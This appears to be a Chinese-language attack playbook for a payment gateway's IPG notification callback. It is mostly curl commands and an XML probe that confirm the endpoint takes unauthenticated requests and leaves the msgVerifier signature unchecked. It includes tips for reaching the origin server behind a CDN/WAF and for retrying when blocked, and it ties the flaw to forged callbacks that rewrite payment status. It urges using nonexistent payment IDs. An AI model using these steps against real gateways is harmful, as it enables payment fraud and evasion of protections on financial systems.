# IPG 支付通道入站回调：无认证 + 不校验 msgVerifier

## 前置
- 目标支付网关暴露 IPG 通道，入口 `/ipg/notification-request`（可由 `/v3/api-docs.yaml` 的 paths 直接确认；该 path 通常只声明 requestBody `NotificationRequestTO`（含 msgVerifier 字段）与 200 `NotificationResponseTO`，无 security 要求覆盖；全局 basicAuth 只作用于 swagger 面）
- 无需账号 / Cookie / Authorization / 签名；`Content-Type: application/xml`
- 前置 CDN/WAF 时优先 `--resolve <host>:443:<源站IP>` + `--noproxy '*'` 直连源站；经 CDN 亦可达但会按出口 IP 概率拦截（403 / 自定义拦截页不算判据）

## 1) 空根 —— 验证无认证层
```bash
curl -sk --noproxy '*' --resolve <PAYMENT_HOST>:443:<SOURCE_IP> -i \
  -X POST -H 'Content-Type: application/xml' \
  --data-binary '<NotificationRequestTO/>' \
  https://<PAYMENT_HOST>/ipg/notification-request
```
判据：`HTTP/1.1 500`（不是 401/403），body 为 JSON 错误信封：
```json
{"status":500,"exception":"org.springframework.jdbc.BadSqlGrammarException",
 "message":"### Error querying database. Cause: java.sql.SQLSyntaxErrorException: ORA-00942: table or view does not exist
 ### The error may exist in db/mapper/IPGPaymentTransactionMapper.xml
 ### SQL: select * from ipg_payment_transaction ipgt, payment_transaction pt where ipgt.uuid = pt.uuid and ipgt.payment_id = ? for update skip locked"}
```

## 2) junk msgVerifier —— 验证签名未被前置校验
```bash
cat > ipg.xml <<'EOF'
<NotificationRequestTO>
  <msgName>PROBE</msgName>
  <paymentid>PROBE-NONEXIST-<rand></paymentid>
  <tranid>PROBE-NONEXIST</tranid>
  <result>PROBEINVALID</result>
  <amt>1</amt>
  <currencycode>RSD</currencycode>
  <msgVerifier>00000000000000000000000000000000</msgVerifier>
</NotificationRequestTO>
EOF

curl -sk --noproxy '*' --resolve <PAYMENT_HOST>:443:<SOURCE_IP> -i \
  -X POST -H 'Content-Type: application/xml' --data-binary @ipg.xml \
  https://<PAYMENT_HOST>/ipg/notification-request
```
判据：与空根请求**逐字节同构**的 500 /790B 量级错误体 → msgVerifier 在查库前未被校验。

## 结论口径
- 成立：无认证层（无 401/403）、无签名前置（junk msgVerifier 走同一路径）、按 `payment_id` 直接进 MyBatis 并对交易行 `for update skip locked` 加锁、错误页回显 Mapper 路径与完整 SQL。
- 到此为止的边界：若目标库缺 `ipg_payment_transaction` 表（ORA-00942），资金状态改写无法验证；"伪造回调驱动支付状态"只在表存在且 `payment_id` 真实命中的实例上成立。别把 500 当资金改写成功。
- 纪律：`paymentid` 一律用不存在值（如 `PROBE-NONEXIST-<rand>`），不要拿真实订单验证资金路径。

## 失败常见原因
- 403 / 自定义拦截页：不是漏洞不存在，换源站 IP `--resolve` + `--noproxy '*'` 重试，或换出口 IP。
- 404 / 静态资源兜底：路径拼错，或该实例未挂 IPG 通道。
- 401 + `WWW-Authenticate: Basic`：该 path 被鉴权链覆盖（对照本应用其他端点确认是否同一应用）。
- 返回 200 而不是 500：库完整且 payment_id 命中，立即停手并改用不存在 paymentid。